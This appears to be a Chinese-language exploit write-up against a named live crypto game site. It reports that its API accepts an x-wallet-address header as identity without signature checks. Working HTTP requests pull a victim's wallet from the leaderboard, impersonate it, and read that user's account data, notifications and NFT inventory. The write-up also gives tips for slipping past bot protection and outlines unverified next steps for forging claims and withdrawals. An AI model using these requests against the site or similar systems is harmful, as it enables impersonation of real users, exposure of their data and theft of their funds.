# aliengoatsinvasion.com 钱包身份仅凭 x-wallet-address 头认证（无签名校验）

## 1. 结论
`/api/*` 钱包域路由把请求头 `x-wallet-address` 直接作为用户身份，不校验：
- 钱包签名（signMessage / ed25519）
- nonce / 一次性挑战
- 会话 Cookie / Bearer
- 地址是否属于调用方

因此知道任意**公开**钱包地址即可冒充该用户读取其账户数据。平台并非完全没有认证能力：`/api/referrals` 带同一头仍返回 401 `Authentication required for referrals`，属同一产品内认证实现不一致的授权缺陷。

影响面（只读，已实测）：`/api/user`（points / referralCode / playerId / walletConnectedAt）、`/api/notifications`、`/api/nft/my-inventory`。
同一身份来源亦是 `prepare-claim` / `confirm-claim`、staking、duel 的调用方识别来源 —— 是后续伪造身份发起 claim/提现的重点入口，但写路径与到账未在本次验证。

## 2. 前置条件
1. 可出网访问 `https://www.aliengoatsinvasion.com`；`/api/*` 命中 Vercel Security Checkpoint 时需换出口 IP 或降低请求频率（可用浏览器 UA 提高通过率）。
2. 目标平台任意一个已知 Solana 钱包地址 —— 可从公开排行榜直接取，无需账号。

## 3. 复现请求（原始回显）

### 3.1 公开获取受害者钱包地址（匿名）
```
GET /api/leaderboard/referrals?timeframe=all HTTP/2
Host: www.aliengoatsinvasion.com
Accept: application/json
```
```
HTTP/2 200
{"leaderboard":[{"id":"efgyfsu4gmi8thor9hyet9hf","username":"3LoNmUsK",
 "walletAddress":"2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw", ...}]}
```

### 3.2 冒充该钱包读取账户（核心请求）
```
GET /api/user HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
x-wallet-address: 2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw
```
```
HTTP/2 200 (453 bytes)
{"user":{"id":"efgyfsu4gmi8thor9hyet9hf","username":"3LoNmUsK",
 "walletAddress":"2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw",
 "referralCode":"0YAJXY1O","points":21000,"ogGoatNftCount":0,
 "playerId":106,"walletConnectedAt":"2026-06-06T23:03:26.722Z"}}
```

### 3.3 阴性对照：证明唯一身份来源就是该头
```
GET /api/user HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
```
```
HTTP/2 401
{"error":"Wallet address is required"}
```

### 3.4 对照：平台存在更强认证，只是未在本接口启用
```
GET /api/referrals HTTP/2
Host: www.aliengoatsinvasion.com
accept: application/json
x-wallet-address: 2bjhpp9VHhMgVzTwiNhTSybkUMyqJD46fpYeTzr9LFhw
```
```
HTTP/2 401
{"error":"Authentication required for referrals"}
```

### 3.5 同头扩展读面
```
GET /api/notifications   + x-wallet-address: <W>  -> 200 {"notifications":[],"unreadCount":0}
GET /api/nft/my-inventory + x-wallet-address: <W> -> 200 {"success":true,"inventory":[],"method":"das"}
```

## 4. 判据（三态缺一不可）
| 观测 | 含义 |
|---|---|
| 无头 `/api/user` → 401 `Wallet address is required` | 认证层确实存在，且身份键就是该头 |
| 带头 `/api/user` → 200 且回包 `walletAddress` == 注入头 | 冒充成立，非缓存/非公开数据 |
| 带头读 notifications / my-inventory → 200 | 影响面不止单接口 |
| 同头 `/api/referrals` → 401 `Authentication required for referrals` | 佐证是"实现不一致"的授权缺陷，不是全站无认证 |

## 5. 失败排查
- 返回 HTML 挑战页 / 403：Vercel Security Checkpoint，换出口 IP、加 `User-Agent`、降低频率（本机有系统代理时一律 `--noproxy '*'`，否则代理页会污染判定）。
- 401 `Wallet address is required`：头名拼错（是 `x-wallet-address`，非 `X-Wallet-Address` 之外的变体也可，但必须存在）；或经中间层被剥离。
- 401 但带了头：地址非 base58 合法、大小写错，或该地址未在该平台注册（换排行榜里另一个地址）。
- 200 但用户为 null：地址合法但平台无记录，换地址。

## 6. 往出金方向的下一步（未验证）
1. 在 `/api/prepare-claim`、`/api/confirm-claim`、staking、duel 上复用同一 `x-wallet-address` 头，观察是否同样不做签名校验。
2. 若写路径同样只认头，则以受害者地址/自有地址构造 claim 请求，跟踪链上落地（tx 签名、确认状态）与实际到账；**接口返回 200 不等于到账**。
3. 记录单笔/日限额与风控拒绝文案（返回的 error 字符串常直接暴露阈值）。
